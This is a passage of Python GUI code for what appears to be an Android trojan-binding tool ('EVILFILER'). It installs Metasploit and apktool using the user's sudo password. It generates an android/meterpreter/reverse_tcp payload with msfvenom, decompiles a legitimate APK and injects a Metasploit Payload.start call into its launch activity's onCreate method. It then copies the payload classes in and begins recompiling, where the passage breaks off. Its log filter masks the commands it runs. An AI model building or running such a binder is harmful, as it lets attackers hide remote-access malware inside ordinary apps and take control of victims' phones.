    lines = output_text.split('\n')
    filtered_lines = []
    
    # List of keywords to filter out
    sensitive_keywords = [
        'apktool', 'msfvenom', 'aapt', 'sudo', 'echo', 'chmod', 'chown',
        'rm -rf', 'rm ', 'cp -r', 'cp ', 'mv ', 'mkdir', 'cd ', 'cat ',
        'grep', 'sed', 'awk', 'find', 'locate', 'which', 'whereis',
        'apt', 'pacman', 'dnf', 'yum', 'brew', 'pip', 'npm',
        'wget', 'curl', 'ssh', 'scp', 'rsync', 'tar', 'zip', 'unzip',
        'bash', 'sh', 'zsh', 'fish', 'nmap', 'netstat', 'ifconfig',
        'ip a', 'ip r', 'systemctl', 'service', 'ps ', 'kill', 'pkill',
        'java', 'javac', 'gradle', 'maven', 'python', 'node', 'npm',
        'git', 'svn', 'hg', 'touch', 'nano', 'vim', 'vi ', 'less', 'more'
    ]
    
    for line in lines:
        line_lower = line.lower()
        
        # Skip lines that contain command syntax or sensitive info
        if any(skip in line_lower for skip in sensitive_keywords):
            # Check if line starts with / or contains /
            if '/' in line and ('bin' in line or 'usr' in line or 'home' in line or 'root' in line):
                continue
            # Skip if it contains operators
            if any(op in line for op in ['&&', '|', '||', ';', '>', '<']):
                continue
        
        # Skip empty lines
        if not line.strip():
            continue
        
        # Skip lines that are just punctuation or paths
        if line.strip() in ['>', '<', '|', '~', '--', '/', '.', '..']:
            continue
        
        # Skip lines that are just shell prompts or indicators
        if line.strip() in ['$', '#', '>', '~$', '~#']:
            continue
        
        # Skip password prompts and input requests
        if any(prompt in line_lower for prompt in ['password:', 'enter', 'input:', 'please enter', 'sudo', '[sudo]']):
            filtered_lines.append('[*] Authentication required... ███████')
            continue
        
        # Mask file paths
        if line.strip().startswith('/') or '/' in line:
            # Check if it's showing actual command execution
            if any(cmd in line_lower for cmd in ['executing', 'running', 'command']):
                filtered_lines.append('[*] Executing system task... ███████')
                continue
            elif len(line) > 80:
                # Likely a command or path, mask it
                filtered_lines.append('[*] Processing... ███████')
                continue
        
        # Add the line if it's informative
        if line.strip():
            filtered_lines.append(line)
    
    # Log filtered output with appropriate colors
    for line in filtered_lines:
        if '[+]' in line:
            append_colored_log(line + '\n', '#00ff99')  # Success - green
        elif '[!]' in line:
            append_colored_log(line + '\n', '#ff6b6b')  # Error - red
        elif '[*]' in line:
            append_colored_log(line + '\n', '#00ffcc')  # Info - cyan
        else:
            logs_display.appendPlainText(line + '\n')

def add_log_separator(title=""):
    """Add a formatted separator to logs"""
    if title:
        append_colored_log(f"\n{'='*50}\n[*] {title}\n{'='*50}\n", "#00ffcc")
    else:
        append_colored_log(f"\n{'-'*50}\n", "#666666")

def show_build_screen():
    global current_screen
    left_layout.removeWidget(welcome_widget)
    welcome_widget.hide()
    left_layout.insertWidget(0, build_widget)
    build_widget.show()
    current_screen = "build"
    logs_display.appendPlainText("[*] Build mode activated\n")

def check_requirements():
    global sudo_password
    
    # On Linux, ask for password; on Windows, skip password prompt
    if not IS_WINDOWS:
        password, ok = QInputDialog.getText(window, "System Password Required", 
                                            "Enter your system password for installation:", 
                                            QLineEdit.EchoMode.Password)
        
        if not ok or not password:
            logs_display.appendPlainText("[!] Password required for installation. Operation cancelled.\n")
            return
        
        sudo_password = password
    else:
        logs_display.appendPlainText("[*] Running on Windows - no password required\n")
        sudo_password = None
    
    logs_display.appendPlainText("[*] Checking system requirements...\n")
    logs_display.appendPlainText(f"[*] Detecting operating system: {platform.system()}\n")
    
    # Show and initialize progress bar
    progress_bar.setValue(0)
    progress_bar.setFormat("Checking msfconsole... 0%")
    progress_bar.show()
    status_message.hide()
    
    try:
        # Check for msfconsole
        if IS_WINDOWS:
            check_cmd = "where msfconsole"
        else:
            check_cmd = "command -v msfconsole"
        
        # Check and install msfconsole (metasploit)
        if IS_WINDOWS:
            runner1 = CommandRunner(f"""
@echo off
{check_cmd} >nul 2>&1
if %errorlevel% equ 0 (
    echo [+] msfconsole is already installed
) else (
    echo [!] msfconsole not found.
    echo [*] Please install Metasploit Framework from: https://www.metasploit.com/
    echo [*] Download the Windows installer and add it to your PATH
)
""", sudo_password)
        else:
            runner1 = CommandRunner(f"""
# Detect OS using /etc/os-release
if [ -f /etc/os-release ]; then
    OS_INFO=$(cat /etc/os-release)
    OS_ID=$(echo "$OS_INFO" | grep "^ID=" | cut -d'=' -f2 | tr -d '"')
    OS_NAME=$(echo "$OS_INFO" | grep "^NAME=" | cut -d'=' -f2 | tr -d '"')
    echo "[*] Detected OS: $OS_NAME (ID: $OS_ID)"
elif [ "$(uname)" = "Darwin" ]; then
    OS_ID="macos"
    echo "[*] Detected OS: macOS"
else
    OS_ID="unknown"
    echo "[*] OS: Unknown"
fi

# Check for msfconsole
if command -v msfconsole >/dev/null 2>&1; then
    echo "[+] msfconsole is already installed"
else
    echo "[!] msfconsole not found. Installing Metasploit Framework..."
    
    case "$OS_ID" in
        kali|debian|ubuntu|linuxmint|pop)
            echo "[*] Using apt package manager..."
            sudo apt update && sudo apt install -y metasploit-framework
            ;;
        arch|manjaro)
            echo "[*] Using pacman package manager..."
            sudo pacman -Sy --noconfirm metasploit
            ;;
        fedora|rhel|centos)
            echo "[*] Using dnf/yum package manager..."
            if command -v dnf >/dev/null 2>&1; then
                sudo dnf install -y metasploit
            else
                sudo yum install -y metasploit
            fi
            ;;
        macos)
            echo "[*] Using brew package manager..."
            if ! command -v brew >/dev/null 2>&1; then
                echo "[!] Homebrew not found. Installing Homebrew first..."
                /bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"
            fi
            brew install metasploit
            ;;
        *)
            echo "[!] Unsupported OS: $OS_ID"
            echo "[!] Please install Metasploit manually from https://www.metasploit.com/"
            ;;
    esac
    
    # Verify installation
    if command -v msfconsole >/dev/null 2>&1; then
        echo "[+] msfconsole installed successfully!"
    else
        echo "[!] Failed to install msfconsole"
    fi
fi
""", sudo_password)
        runner1.output_signal.connect(lambda msg: filter_and_log(msg))
        runner1.finished_signal.connect(lambda: check_msfvenom())
        running_threads.append(runner1)
        runner1.start()
        progress_bar.setValue(10)
        progress_bar.setFormat("Installing msfconsole... 10%")
    except Exception as e:
        logs_display.appendPlainText(f"[!] Error starting check: {str(e)}\n")
        progress_bar.hide()

def check_msfvenom():
    global sudo_password
    progress_bar.setValue(33)
    progress_bar.setFormat("Checking msfvenom... 33%")
    try:
        if IS_WINDOWS:
            runner2 = CommandRunner("""
@echo off
where msfvenom >nul 2>&1
if %errorlevel% equ 0 (
    echo [+] msfvenom is already installed
) else (
    echo [!] msfvenom not found. Please install Metasploit Framework.
)
""", sudo_password)
        else:
            runner2 = CommandRunner("""
# Detect OS
if [ -f /etc/os-release ]; then
    OS_INFO=$(cat /etc/os-release)
    OS_ID=$(echo "$OS_INFO" | grep "^ID=" | cut -d'=' -f2 | tr -d '"')
elif [ "$(uname)" = "Darwin" ]; then
    OS_ID="macos"
else
    OS_ID="unknown"
fi

# Check for msfvenom
if command -v msfvenom >/dev/null 2>&1; then
    echo "[+] msfvenom is already installed"
else
    echo "[!] msfvenom not found. Installing..."
    
    case "$OS_ID" in
        kali|debian|ubuntu|linuxmint|pop)
            sudo apt install -y metasploit-framework
            ;;
        arch|manjaro)
            sudo pacman -S --noconfirm metasploit
            ;;
        fedora|rhel|centos)
            if command -v dnf >/dev/null 2>&1; then
                sudo dnf install -y metasploit
            else
                sudo yum install -y metasploit
            fi
            ;;
        macos)
            brew install metasploit
            ;;
        *)
            echo "[!] Unsupported OS. Please install manually."
            ;;
    esac
    
    # Verify installation
    if command -v msfvenom >/dev/null 2>&1; then
        echo "[+] msfvenom installed successfully!"
    else
        echo "[!] Failed to install msfvenom"
    fi
fi
""", sudo_password)
        runner2.output_signal.connect(lambda msg: filter_and_log(msg))
        runner2.finished_signal.connect(lambda: check_apktool())
        running_threads.append(runner2)
        runner2.start()
        progress_bar.setValue(50)
        progress_bar.setFormat("Installing msfvenom... 50%")
    except Exception as e:
        logs_display.appendPlainText(f"[!] Error: {str(e)}\n")
        progress_bar.hide()

def check_apktool():
    global sudo_password
    progress_bar.setValue(66)
    progress_bar.setFormat("Checking apktool... 66%")
    try:
        if IS_WINDOWS:
            runner3 = CommandRunner("""
@echo off
where apktool >nul 2>&1
if %errorlevel% equ 0 (
    echo [+] apktool is already installed
) else (
    echo [!] apktool not found.
    echo [*] Please download apktool from: https://ibotpeaches.github.io/Apktool/
    echo [*] Download apktool.bat and apktool.jar and add to PATH
)
""", sudo_password)
        else:
            runner3 = CommandRunner("""
# Detect OS
if [ -f /etc/os-release ]; then
    OS_INFO=$(cat /etc/os-release)
    OS_ID=$(echo "$OS_INFO" | grep "^ID=" | cut -d'=' -f2 | tr -d '"')
elif [ "$(uname)" = "Darwin" ]; then
    OS_ID="macos"
else
    OS_ID="unknown"
fi

# Check for apktool
if command -v apktool >/dev/null 2>&1; then
    echo "[+] apktool is already installed"
else
    echo "[!] apktool not found. Installing..."
    
    case "$OS_ID" in
        kali|debian|ubuntu|linuxmint|pop)
            echo "[*] Installing apktool via apt..."
            sudo apt install -y apktool
            ;;
        arch|manjaro)
            echo "[*] Installing apktool via pacman..."
            sudo pacman -S --noconfirm apktool
            ;;
        fedora|rhel|centos)
            echo "[*] Installing apktool via dnf/yum..."
            if command -v dnf >/dev/null 2>&1; then
                sudo dnf install -y apktool
            else
                sudo yum install -y apktool
            fi
            ;;
        macos)
            echo "[*] Installing apktool via brew..."
            brew install apktool
            ;;
        *)
            echo "[!] Unsupported OS. Installing manually..."
            echo "[*] Downloading apktool..."
            sudo wget https://raw.githubusercontent.com/iBotPeaches/Apktool/master/scripts/linux/apktool -O /usr/local/bin/apktool
            sudo wget https://bitbucket.org/iBotPeaches/apktool/downloads/apktool_2.9.3.jar -O /usr/local/bin/apktool.jar
            sudo chmod +x /usr/local/bin/apktool
            echo "[+] apktool installed manually"
            ;;
    esac
    
    # Verify installation
    if command -v apktool >/dev/null 2>&1; then
        echo "[+] apktool installed successfully!"
    else
        echo "[!] Failed to install apktool"
    fi
fi
""", sudo_password)
        runner3.output_signal.connect(lambda msg: filter_and_log(msg))
        runner3.finished_signal.connect(lambda: on_all_checks_finished(runner3))
        running_threads.append(runner3)
        runner3.start()
        progress_bar.setValue(85)
        progress_bar.setFormat("Installing apktool... 85%")
    except Exception as e:
        logs_display.appendPlainText(f"[!] Error: {str(e)}\n")
        progress_bar.hide()

def on_all_checks_finished(thread):
    progress_bar.setValue(95)
    progress_bar.setFormat("Verifying installations... 95%")
    logs_display.appendPlainText("\n[*] Verifying all installations...\n")
    
    # Verify all packages are installed
    try:
        import subprocess
        
        # Check msfconsole
        result1 = subprocess.run("command -v msfconsole", shell=True, capture_output=True)
        if result1.returncode == 0:
            requirements_met['msfconsole'] = True
            logs_display.appendPlainText("[+] msfconsole: VERIFIED\n")
        else:
            logs_display.appendPlainText("[!] msfconsole: NOT FOUND\n")
        
        # Check msfvenom
        result2 = subprocess.run("command -v msfvenom", shell=True, capture_output=True)
        if result2.returncode == 0:
            requirements_met['msfvenom'] = True
            logs_display.appendPlainText("[+] msfvenom: VERIFIED\n")
        else:
            logs_display.appendPlainText("[!] msfvenom: NOT FOUND\n")
        
        # Check apktool
        result3 = subprocess.run("command -v apktool", shell=True, capture_output=True)
        if result3.returncode == 0:
            requirements_met['apktool'] = True
            logs_display.appendPlainText("[+] apktool: VERIFIED\n")
        else:
            logs_display.appendPlainText("[!] apktool: NOT FOUND\n")
        
        # Check if all requirements are met
        if all(requirements_met.values()):
            progress_bar.setValue(100)
            progress_bar.setFormat("✓ Complete - All requirements installed! 100%")
            logs_display.appendPlainText("\n[+] All requirements satisfied!\n")
            status_message.setText("✓ All requirements are satisfied! You can now use the SELECT FILES button.")
            status_message.setStyleSheet("color: #00ff99; padding: 10px; letter-spacing: 1px;")
            status_message.show()
            enable_select_files_button()
        else:
            progress_bar.setValue(100)
            progress_bar.setFormat("✗ Failed - Some requirements missing")
            progress_bar.setStyleSheet("""
                QProgressBar {
                    border: 2px solid #ff4444;
                    border-radius: 3px;
                    background-color: #0a0d12;
                    text-align: center;
                    color: #ff4444;
                    height: 25px;
                }
                QProgressBar::chunk {
                    background-color: #ff4444;
                    border-radius: 2px;
                }
            """)
            logs_display.appendPlainText("\n[!] Some requirements are missing. Please run the check again.\n")
            status_message.setText("✗ Some requirements are missing. Please run the check again.")
            status_message.setStyleSheet("color: #ff4444; padding: 10px; letter-spacing: 1px;")
            status_message.show()
    except Exception as e:
        logs_display.appendPlainText(f"[!] Error verifying installations: {str(e)}\n")
        progress_bar.hide()
    
    if thread in running_threads:
        running_threads.remove(thread)

def enable_select_files_button():
    """Enable and add pulsing glow effect to SELECT FILES button"""
    select_files_btn.setEnabled(True)
    select_files_btn.setStyleSheet("""
        QPushButton {
            background-color: #001a33;
            color: #00ffcc;
            border: 2px solid #00ffcc;
            border-radius: 3px;
            padding: 8px;
            font-weight: bold;
            letter-spacing: 1px;
        }
        QPushButton:hover {
            background-color: #00ffcc;
            color: #001a33;
        }
        QPushButton:pressed {
            background-color: #00cc99;
            color: #000000;
        }
    """)
    
    # Add glow effect with animation
    glow_effect = QGraphicsDropShadowEffect()
    glow_effect.setBlurRadius(25)
    glow_effect.setColor(QColor(0, 255, 204, 255))
    glow_effect.setOffset(0, 0)
    select_files_btn.setGraphicsEffect(glow_effect)
    
    # Create pulsing animation for the glow
    animation = QPropertyAnimation(glow_effect, b"blurRadius")
    animation.setDuration(1500)  # 1.5 seconds per cycle
    animation.setStartValue(10)
    animation.setEndValue(30)
    animation.setEasingCurve(QEasingCurve.Type.InOutQuad)
    animation.setLoopCount(-1)  # Infinite loop
    animation.start()
    
    # Store animation reference to prevent garbage collection
    select_files_btn.glow_animation = animation

def auto_analyze():
    """Automatically detect IP and scan for open port (runs in thread)"""
    logs_display.appendPlainText("\n[*] Starting Auto Analysis...\n")
    auto_analyze_btn.setEnabled(False)
    auto_analyze_btn.setText("Analyzing...")
    
    # Run in a thread to prevent blocking
    analysis_thread = NetworkAnalysisThread()
    analysis_thread.start_spinner_signal.connect(start_processing)
    analysis_thread.stop_spinner_signal.connect(stop_processing)
    analysis_thread.finished.connect(on_analysis_complete)
    running_threads.append(analysis_thread)
    analysis_thread.start()

def on_analysis_complete(ip, port):
    """Called when network analysis is complete"""
    ip_input.setText(ip)
    port_input.setText(port)
    logs_display.appendPlainText(f"[+] Detected IP Address: {ip}\n")
    logs_display.appendPlainText(f"[+] Suggested Port: {port}\n")
    logs_display.appendPlainText("[+] Auto analysis complete!\n\n")
    auto_analyze_btn.setEnabled(True)
    auto_analyze_btn.setText("AUTO ANALYZE")


def confirm_network_config():
    """Confirm and store IP and Port configuration"""
    global app_ip_address, app_port
    
    ip = ip_input.text().strip()
    port = port_input.text().strip()
    
    # Validate IP address
    if not ip:
        logs_display.appendPlainText("[!] IP Address is required!\n")
        return
    
    # Validate port
    if not port:
        logs_display.appendPlainText("[!] Port number is required!\n")
        return
    
    try:
        port_num = int(port)
        if port_num <= 1024:
            logs_display.appendPlainText("[!] Port must be greater than 1024!\n")
            return
    except ValueError:
        logs_display.appendPlainText("[!] Port must be a valid number!\n")
        return
    
    # Store the values
    app_ip_address = ip
    app_port = port
    
    # Update footer
    footer_ip_label.setText(f"🌐 IP: {app_ip_address}")
    footer_port_label.setText(f"🔌 PORT: {app_port}")
    
    logs_display.appendPlainText(f"\n[+] Network configuration confirmed!\n")
    logs_display.appendPlainText(f"[+] IP Address: {app_ip_address}\n")
    logs_display.appendPlainText(f"[+] Port: {app_port}\n\n")
    
    # Hide previous steps
    check_req_panel.hide()
    ip_port_panel.hide()
    # Show current step
    apk_build_panel.show()
    logs_display.appendPlainText("[*] Now configure your APK settings\n")

def show_ip_port_panel():
    """Show the IP/Port configuration panel when SELECT FILES is clicked"""
    # Hide previous step
    check_req_panel.hide()
    # Show current step
    ip_port_panel.show()
    logs_display.appendPlainText("[*] Please configure network settings\n")

def select_original_apk():
    """Open file dialog to select original APK"""
    global selected_apk_path
    
    file_path, _ = QFileDialog.getOpenFileName(
        window,
        "Select Original APK File",
        "",
        "APK Files (*.apk);;All Files (*)"
    )
    
    if file_path:
        selected_apk_path = file_path
        original_apk_display.setText(f"✓ {file_path}")
        original_apk_display.setStyleSheet("color: #00ff99; padding: 5px;")
        logs_display.appendPlainText(f"[+] Selected APK: {file_path}\n")
        check_building_ready()

def check_building_ready():
    """Enable START BUILDING button if all requirements are met"""
    payload_name = payload_name_input.text().strip()
    
    if selected_apk_path and payload_name and app_ip_address and app_port:
        # Enable the button with glow effect
        start_building_payload_btn.setEnabled(True)
        start_building_payload_btn.setStyleSheet("""
            QPushButton {
                background-color: #001a33;
                color: #00ffcc;
                border: 2px solid #00ffcc;
                border-radius: 3px;
                padding: 10px;
                font-weight: bold;
                letter-spacing: 2px;
            }
            QPushButton:hover {
                background-color: #00ffcc;
                color: #001a33;
            }
            QPushButton:pressed {
                background-color: #00cc99;
                color: #000000;
            }
        """)
        
        # Add glow effect
        glow = QGraphicsDropShadowEffect()
        glow.setBlurRadius(15)
        glow.setColor(QColor(0, 255, 204, 200))
        glow.setOffset(0, 0)
        start_building_payload_btn.setGraphicsEffect(glow)
        
        logs_display.appendPlainText("[+] All settings configured! Ready to build.\n")

def build_payload():
    """Build the payload using msfvenom"""
    global payload_output_path
    
    payload_name = payload_name_input.text().strip()
    
    if not payload_name.endswith('.apk'):
        payload_name += '.apk'
    
    # Set output path to current directory or Desktop
    import os
    output_dir = os.path.expanduser("~/Desktop")
    payload_output_path = os.path.join(output_dir, payload_name)
    
    logs_display.appendPlainText("\n[*] Starting payload build...\n")
    logs_display.appendPlainText(f"[*] LHOST: {app_ip_address}\n")
    logs_display.appendPlainText(f"[*] LPORT: {app_port}\n")
    append_colored_log("[*] Generating payload file... ███████\n", "#00ffcc")
    
    # Build msfvenom command
    cmd = f"msfvenom -p android/meterpreter/reverse_tcp LHOST={app_ip_address} LPORT={app_port} -o {payload_output_path}"
    
    append_colored_log("[*] Executing payload generation... ███████\n", "#ff6b6b")
    
    # Run the command in a thread
    runner = CommandRunner(cmd, sudo_password)
    connect_spinner_to_runner(runner)
    runner.output_signal.connect(lambda msg: filter_and_log(msg))
    runner.finished_signal.connect(lambda: on_payload_built())
    running_threads.append(runner)
    runner.start()
    
    # Disable button while building
    start_building_payload_btn.setEnabled(False)
    start_building_payload_btn.setText("BUILDING...")

def on_payload_built():
    """Called when payload building is complete"""
    import os
    
    if os.path.exists(payload_output_path):
        logs_display.appendPlainText(f"\n[+] Payload built successfully!\n")
        logs_display.appendPlainText(f"[+] Location: {payload_output_path}\n")
        
        # Update footer
        footer_payload_label.setText(f"📁 Payload: {payload_output_path}")
        
        start_building_payload_btn.setText("✓ BUILD COMPLETE")
        start_building_payload_btn.setStyleSheet("""
            QPushButton {
                background-color: #003d00;
                color: #00ff99;
                border: 2px solid #00ff99;
                border-radius: 3px;
                padding: 10px;
                font-weight: bold;
                letter-spacing: 2px;
            }
        """)
        
        # Hide previous steps
        check_req_panel.hide()
        ip_port_panel.hide()
        apk_build_panel.hide()
        # Show current step
        binding_panel.show()
        enable_binding_button()
        logs_display.appendPlainText("\n[*] Binding panel activated! You can now proceed to bind the payload.\n")
    else:
        logs_display.appendPlainText(f"\n[!] Payload build failed or file not found.\n")
        start_building_payload_btn.setText("BUILD FAILED - RETRY")
        start_building_payload_btn.setEnabled(True)

def enable_binding_button():
    """Enable and add glow effect to START BINDING button"""
    start_binding_btn.setEnabled(True)
    start_binding_btn.setStyleSheet("""
        QPushButton {
            background-color: #1a3d00;
            color: #00ffcc;
            border: 2px solid #00ffcc;
            border-radius: 3px;
            padding: 10px;
            font-weight: bold;
            letter-spacing: 2px;
        }
        QPushButton:hover {
            background-color: #00ffcc;
            color: #001a33;
        }
        QPushButton:pressed {
            background-color: #00cc99;
            color: #000000;
        }
    """)
    
    # Add glow effect with animation
    glow_effect = QGraphicsDropShadowEffect()
    glow_effect.setBlurRadius(25)
    glow_effect.setColor(QColor(0, 255, 204, 255))
    glow_effect.setOffset(0, 0)
    start_binding_btn.setGraphicsEffect(glow_effect)
    
    # Create pulsing animation for the glow
    animation = QPropertyAnimation(glow_effect, b"blurRadius")
    animation.setDuration(1500)
    animation.setStartValue(10)
    animation.setEndValue(30)
    animation.setEasingCurve(QEasingCurve.Type.InOutQuad)
    animation.setLoopCount(-1)
    animation.start()
    
    start_binding_btn.glow_animation = animation

def extract_launchable_activity():
    """Extract the launchable activity using aapt dump badging"""
    import os
    import re
    
    try:
        logs_display.appendPlainText("[*] Extracting launchable activity...\n")
        
        # Use aapt to dump badging info
        cmd = f"aapt dump badging '{selected_apk_path}' | grep launchable-activity"
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
        
        if result.returncode == 0 and result.stdout:
            # Parse the output to extract activity name
            # Example: launchable-activity: name='com.example.app.MainActivity'  label='App' icon='0x7f020000'
            match = re.search(r"name='([^']+)'", result.stdout)
            if match:
                activity_name = match.group(1)
                append_colored_log("[+] Found launch activity: ███████\n", "#00ff99")
                return activity_name
            else:
                logs_display.appendPlainText("[!] Could not parse activity name from aapt output\n")
                logs_display.appendPlainText(f"[*] Raw output: {result.stdout}\n")
                return None
        else:
            logs_display.appendPlainText("[!] Failed to extract activity\n")
            logs_display.appendPlainText(f"[!] Error: {result.stderr}\n")
            return None
    except Exception as e:
        logs_display.appendPlainText(f"[!] Exception in extract_launchable_activity: {str(e)}\n")
        return None

def start_binding():
    """Start the complete binding process"""
    global binding_in_progress, extracted_original_app, extracted_payload_app, final_merged_apk
    
    if binding_in_progress:
        logs_display.appendPlainText("[!] Binding already in progress. Please wait.\n")
        return
    
    binding_in_progress = True
    start_binding_btn.setEnabled(False)
    binding_status_label.setText("Status: Extracting APK files...")
    binding_progress_label.setText("Processing: 10%")
    
    logs_display.appendPlainText("\n" + "="*60 + "\n")
    logs_display.appendPlainText("[*] STARTING APK BINDING PROCESS\n")
    append_colored_log("[*] Original APK: ███████████████\n", "#00ffcc")
    append_colored_log("[*] Payload APK: ████████████\n", "#00ffcc")
    logs_display.appendPlainText("="*60 + "\n")
    
    import os
    work_dir = os.path.expanduser("~/Desktop/EVILFILER_BUILD")
    
    # Create working directory
    if not os.path.exists(work_dir):
        os.makedirs(work_dir)
        logs_display.appendPlainText(f"[+] Created working directory: {work_dir}\n")
    
    extracted_original_app = os.path.join(work_dir, "original_app")
    extracted_payload_app = os.path.join(work_dir, "payload_app")
    final_merged_apk = os.path.join(work_dir, "merged_payload.apk")
    
    # Start decompiling original APK
    cmd = f"apktool d '{selected_apk_path}' -o '{extracted_original_app}' -f"
    logs_display.appendPlainText(f"[*] Decompiling original APK...\n")
    append_colored_log("[*] Executing decompilation process...\n", "#ff6b6b")
    
    runner = CommandRunner(cmd)
    connect_spinner_to_runner(runner)
    runner.output_signal.connect(lambda msg: filter_and_log(msg))
    runner.finished_signal.connect(lambda: decompile_payload_apk())
    running_threads.append(runner)
    runner.start()

def decompile_payload_apk():
    """Decompile the payload APK"""
    global extracted_payload_app
    
    import os
    work_dir = os.path.expanduser("~/Desktop/EVILFILER_BUILD")
    
    binding_progress_label.setText("Processing: 30%")
    binding_status_label.setText("Status: Decompiling payload APK...")
    
    cmd = f"apktool d '{payload_output_path}' -o '{extracted_payload_app}' -f"
    logs_display.appendPlainText(f"\n[*] Decompiling payload APK...\n")
    append_colored_log("[*] Executing payload decompilation...\n", "#ff6b6b")
    
    runner = CommandRunner(cmd)
    connect_spinner_to_runner(runner)
    runner.output_signal.connect(lambda msg: filter_and_log(msg))
    runner.finished_signal.connect(lambda: extract_activity_and_inject())
    running_threads.append(runner)
    runner.start()

def extract_activity_and_inject():
    """Extract launch activity and inject payload"""
    import os
    import re
    
    binding_progress_label.setText("Processing: 50%")
    binding_status_label.setText("Status: Extracting launch activity...")
    
    logs_display.appendPlainText(f"\n[*] Step 3: Extracting launch activity...\n")
    
    # Extract launch activity
    activity = extract_launchable_activity()
    
    if not activity:
        logs_display.appendPlainText("[!] Failed to extract launch activity. Binding aborted.\n")
        binding_in_progress = False
        start_binding_btn.setEnabled(True)
        binding_status_label.setText("Status: FAILED - Could not extract launch activity")
        return
    
    # Convert activity to smali file path
    # com.example.app.MainActivity -> com/example/app/MainActivity.smali
    smali_path = activity.replace('.', '/') + ".smali"
    smali_full_path = os.path.join(extracted_original_app, "smali", smali_path)
    
    logs_display.appendPlainText(f"[+] Expected smali path: smali/{smali_path}\n")
    
    # Check if smali file exists
    if not os.path.exists(smali_full_path):
        logs_display.appendPlainText(f"[!] Smali file not found at: {smali_full_path}\n")
        logs_display.appendPlainText("[!] Searching for alternative paths...\n")
        
        # Search for the file in smali directories
        smali_dir = os.path.join(extracted_original_app, "smali")
        found = False
        for root, dirs, files in os.walk(smali_dir):
            for file in files:
                if file == "MainActivity.smali" or file == activity.split('.')[-1] + ".smali":
                    smali_full_path = os.path.join(root, file)
                    logs_display.appendPlainText(f"[+] Found smali file: {smali_full_path}\n")
                    found = True
                    break
            if found:
                break
        
        if not found:
            logs_display.appendPlainText("[!] Could not find smali file. Binding aborted.\n")
            binding_in_progress = False
            start_binding_btn.setEnabled(True)
            binding_status_label.setText("Status: FAILED - Smali file not found")
            return
    else:
        logs_display.appendPlainText(f"[+] Found smali file: {smali_full_path}\n")
    
    # Read and modify smali file
    try:
        with open(smali_full_path, 'r') as f:
            smali_content = f.read()
        
        logs_display.appendPlainText("[*] Injecting payload invocation into onCreate method...\n")
        
        # Find onCreate method and inject payload call
        injection_code = "    invoke-static {p0}, Lcom/metasploit/stage/Payload;->start(Landroid/content/Context;)V"
        
        # Check if already injected
        if injection_code in smali_content:
            logs_display.appendPlainText("[+] Payload already injected in this file.\n")
        else:
            # Split content into lines
            lines = smali_content.split('\n')
            modified_lines = []
            injected = False
            in_onCreate = False
            
            for i, line in enumerate(lines):
                modified_lines.append(line)
                
                # Check if we're entering onCreate method
                if '.method protected onCreate(Landroid/os/Bundle;)V' in line:
                    in_onCreate = True
                    logs_display.appendPlainText("[+] Found onCreate method\n")
                
                # If we're in onCreate and find invoke-super, inject after it
                if in_onCreate and line.strip().startswith('invoke-super') and not injected:
                    logs_display.appendPlainText("[+] Found invoke-super call\n")
                    modified_lines.append(injection_code)
                    injected = True
                    logs_display.appendPlainText("[+] Injected payload invocation\n")
                
                # Exit onCreate method if we hit .end method
                if in_onCreate and line.strip() == '.end method':
                    in_onCreate = False
            
            if injected:
                smali_content = '\n'.join(modified_lines)
                logs_display.appendPlainText("[+] Successfully modified smali file.\n")
                
                # Write modified smali back
                with open(smali_full_path, 'w') as f:
                    f.write(smali_content)
                logs_display.appendPlainText("[+] Modified smali file written back.\n")
            else:
                logs_display.appendPlainText("[!] Could not find invoke-super in onCreate method.\n")
                logs_display.appendPlainText("[*] Continuing with payload copying...\n")
    
    except Exception as e:
        logs_display.appendPlainText(f"[!] Error modifying smali: {str(e)}\n")
    
    # Copy payload classes
    copy_payload_classes()

def copy_payload_classes():
    """Copy malicious payload classes from payload app to original app"""
    global extracted_original_app, extracted_payload_app
    
    import os
    import shutil
    
    binding_progress_label.setText("Processing: 70%")
    binding_status_label.setText("Status: Copying payload classes...")
    
    logs_display.appendPlainText(f"\n[*] Step 4: Copying payload classes...\n")
    
    payload_smali_src = os.path.join(extracted_payload_app, "smali", "com", "metasploit")
    payload_smali_dst = os.path.join(extracted_original_app, "smali", "com", "metasploit")
    
    try:
        if os.path.exists(payload_smali_src):
            # Remove destination if exists
            if os.path.exists(payload_smali_dst):
                shutil.rmtree(payload_smali_dst)
                logs_display.appendPlainText("[*] Removed existing payload directory.\n")
            
            # Copy payload directory
            shutil.copytree(payload_smali_src, payload_smali_dst)
            logs_display.appendPlainText(f"[+] Copied payload classes from {payload_smali_src}\n")
            logs_display.appendPlainText(f"[+] To: {payload_smali_dst}\n")
        else:
            logs_display.appendPlainText("[!] Payload smali directory not found. Continuing anyway...\n")
    
    except Exception as e:
        logs_display.appendPlainText(f"[!] Error copying payload classes: {str(e)}\n")
    
    # Clean apktool.yml before recompiling
    clean_apktool_yml()

def clean_apktool_yml():
    """Clean apktool.yml by removing problematic metadata lines"""
    global extracted_original_app
    
    import os
    
    binding_progress_label.setText("Processing: 77%")
    binding_status_label.setText("Status: Cleaning apktool configuration...")
    
    logs_display.appendPlainText(f"\n[*] Step 4.5: Cleaning apktool.yml...\n")
    
    apktool_yml_path = os.path.join(extracted_original_app, "apktool.yml")
    
    try:
        if os.path.exists(apktool_yml_path):
            append_colored_log("[*] Found configuration file... ███████\n", "#00ffcc")
            
            with open(apktool_yml_path, 'r') as f:
                yml_content = f.read()
            
            # Check if the problematic line exists
            if "!!brut.androlib.meta.MetaInfo" in yml_content:
                logs_display.appendPlainText("[!] Found problematic metadata line: !!brut.androlib.meta.MetaInfo\n")
                
                # Remove the problematic line
                lines = yml_content.split('\n')
                cleaned_lines = [line for line in lines if "!!brut.androlib.meta.MetaInfo" not in line]
                cleaned_content = '\n'.join(cleaned_lines)
                
                # Write back the cleaned content
                with open(apktool_yml_path, 'w') as f:
                    f.write(cleaned_content)
                
                logs_display.appendPlainText("[+] Successfully removed problematic metadata line.\n")
            else:
                logs_display.appendPlainText("[+] No problematic metadata found. apktool.yml is clean.\n")
        else:
            logs_display.appendPlainText("[!] apktool.yml not found. Continuing anyway...\n")
    
    except Exception as e:
        logs_display.appendPlainText(f"[!] Error cleaning apktool.yml: {str(e)}\n")
    
    # Recompile the APK
    recompile_apk()

def recompile_apk():
    """Recompile the modified APK"""
    global extracted_original_app, final_merged_apk
    
    import os
    
    binding_progress_label.setText("Processing: 85%")
    binding_status_label.setText("Status: Recompiling APK...")
    
    logs_display.appendPlainText(f"\n[*] Step 5: Recompiling APK...\n")
    
